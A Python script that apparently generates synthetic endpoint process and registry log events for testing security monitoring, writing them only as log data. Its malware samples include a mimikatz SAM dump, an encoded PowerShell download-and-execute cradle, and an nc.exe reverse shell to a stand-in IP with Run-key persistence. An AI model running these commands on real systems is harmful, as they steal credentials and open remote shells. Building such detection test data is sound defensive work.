import argparse
import json
import os
import random
import time
from datetime import datetime

from ecs_logger import append_ecs_event, build_endpoint_ecs

os.makedirs("logs", exist_ok=True)
LOG_FILE = "logs/endpoint.log"

HOSTS = ["workstation-admin", "finance-pc", "hr-laptop", "dev-box"]
USERS = ["jdoe", "asmith", "lking", "admin_local"]

NORMAL_PROCESSES = [
    {"name": "chrome.exe", "cmdline": "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe --type=renderer"},
    {"name": "outlook.exe", "cmdline": "C:\\Program Files\\Microsoft Office\\root\\Office16\\outlook.exe"},
    {"name": "slack.exe", "cmdline": "C:\\Users\\{user}\\AppData\\Local\\slack\\slack.exe"},
    {"name": "git.exe", "cmdline": "C:\\Program Files\\Git\\bin\\git.exe status"},
    {"name": "vscode.exe", "cmdline": "C:\\Users\\{user}\\AppData\\Local\\Programs\\Microsoft VS Code\\Code.exe"},
    {"name": "python.exe", "cmdline": "python.exe -m pip install flask"},
]

MALWARE_PROCESSES = [
    {"name": "mimikatz.exe", "cmdline": "C:\\temp\\mimikatz.exe privilege::debug lsadump::sam exit"},
    {
        "name": "powershell.exe",
        "cmdline": "powershell.exe -ExecutionPolicy Bypass -windowstyle hidden -enc aWV4IChOZXctT2JqZWN0IE5ldC5XZWJDbGllbnQpLkRvd25sb2FkU3RyaW5nKCdodHRwOi8vMjAzLjAuMTEzLjUvcGF5bG9hZCcp",
    },
    {"name": "nc.exe", "cmdline": "C:\\windows\\temp\\nc.exe -e cmd.exe 198.51.100.12 4444"},
    {"name": "whoami.exe", "cmdline": "whoami /priv"},
]


def emit_once() -> None:
    now = datetime.now().isoformat()
    host = random.choice(HOSTS)
    user = random.choice(USERS)
    rand = random.random()

    if rand < 0.82:
        proc = random.choice(NORMAL_PROCESSES)
        event = {
            "timestamp": now,
            "host": host,
            "event_type": "process_creation",
            "user": user,
            "process_name": proc["name"],
            "cmdline": proc["cmdline"].format(user=user),
            "details": "Process spawned successfully",
        }
    elif rand < 0.92:
        event = {
            "timestamp": now,
            "host": host,
            "event_type": "registry_change",
            "user": user,
            "process_name": "explorer.exe",
            "target_path": "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced\\Hidden",
            "action": "Modified",
            "details": "Value set to 1",
        }
    elif rand < 0.96:
        proc = random.choice(MALWARE_PROCESSES)
        event = {
            "timestamp": now,
            "host": host,
            "event_type": "process_creation",
            "user": "SYSTEM" if "mimikatz" in proc["name"] else user,
            "process_name": proc["name"],
            "cmdline": proc["cmdline"],
            "details": "Process spawned with elevated privileges",
        }
    else:
        event = {
            "timestamp": now,
            "host": host,
            "event_type": "registry_change",
            "user": "admin_local",
            "process_name": "reg.exe",
            "target_path": "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater",
            "action": "Created",
            "details": "Value: C:\\windows\\temp\\nc.exe -e cmd.exe 198.51.100.12 4444",
        }

    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(json.dumps(event) + "\n")
        f.flush()

    append_ecs_event("endpoint_ecs", build_endpoint_ecs(event))


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--burst", type=int, default=0, help="Generate N endpoint events immediately and exit")
    args = parser.parse_args()

    if args.burst > 0:
        for _ in range(args.burst):
            emit_once()
        print(f"[Endpoint Simulator] Generated {args.burst} raw + ECS endpoint events.")
        return

    print("Starting Endpoint Log Simulator (Raw + ECS NDJSON)... writing to", LOG_FILE)
    while True:
        try:
            emit_once()
            time.sleep(random.uniform(1.0, 3.5))
        except KeyboardInterrupt:
            print("\nEndpoint Log Simulator stopped.")
            break


if __name__ == "__main__":
    main()
